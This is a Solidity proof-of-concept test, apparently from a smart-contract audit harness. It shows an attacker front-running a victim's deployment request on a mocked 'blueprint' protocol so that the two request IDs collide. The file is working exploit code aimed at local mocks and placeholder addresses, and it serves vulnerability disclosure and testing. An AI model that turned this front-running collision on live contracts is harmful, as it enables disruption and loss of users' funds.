// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC721.sol";
import "../MockERC20.sol";

contract Exploit_9013_L07_r1 is ExhibitHarness {
    MockERC721 nft;
    address constant VICTIM = address(0xB0B);
    address constant ATTACKER = address(0xA11CE);
    address constant FEE = address(0xFEE);
    bytes32 constant VICTIM_PID = bytes32(uint256(0x1111));
    bytes32 constant ATTACKER_PID = bytes32(uint256(0x2222));
    string constant PROP = "proposal";
    string constant URL = "url";

    function _setup() private {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);
        blueprint.setUpdateCreateAgentTokenCost(address(mockToken), 50e18);
        blueprint.setFeeCollectionWalletAddress(FEE);
        nft = new MockERC721();
        blueprint.setNFTContractAddress(address(nft));
        nft.mint(ATTACKER, 0);
        blueprint.addWhitelistAddress(ATTACKER);
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_front_run", 1);
        _impact("cond_specific_timing", 1);

        _setup();
        _victim(VICTIM);
        _attacker(ATTACKER);
        _protocol(address(blueprint));
        _measureToken(address(mockToken));

        vm.prank(VICTIM);
        bytes32 victimReq = blueprint.createProjectIDAndDeploymentRequest(VICTIM_PID, PROP, URL);

        vm.prank(ATTACKER);
        bytes32 attackerReq = blueprint.createAgentWithWhitelistUsers(
            ATTACKER_PID, PROP, address(0), URL, 0
        );

        // Harmful outcome: attacker's requestID collides with victim's in-flight requestID
        assertEq(attackerReq, victimReq, "requestID collision did not occur");
    }
}
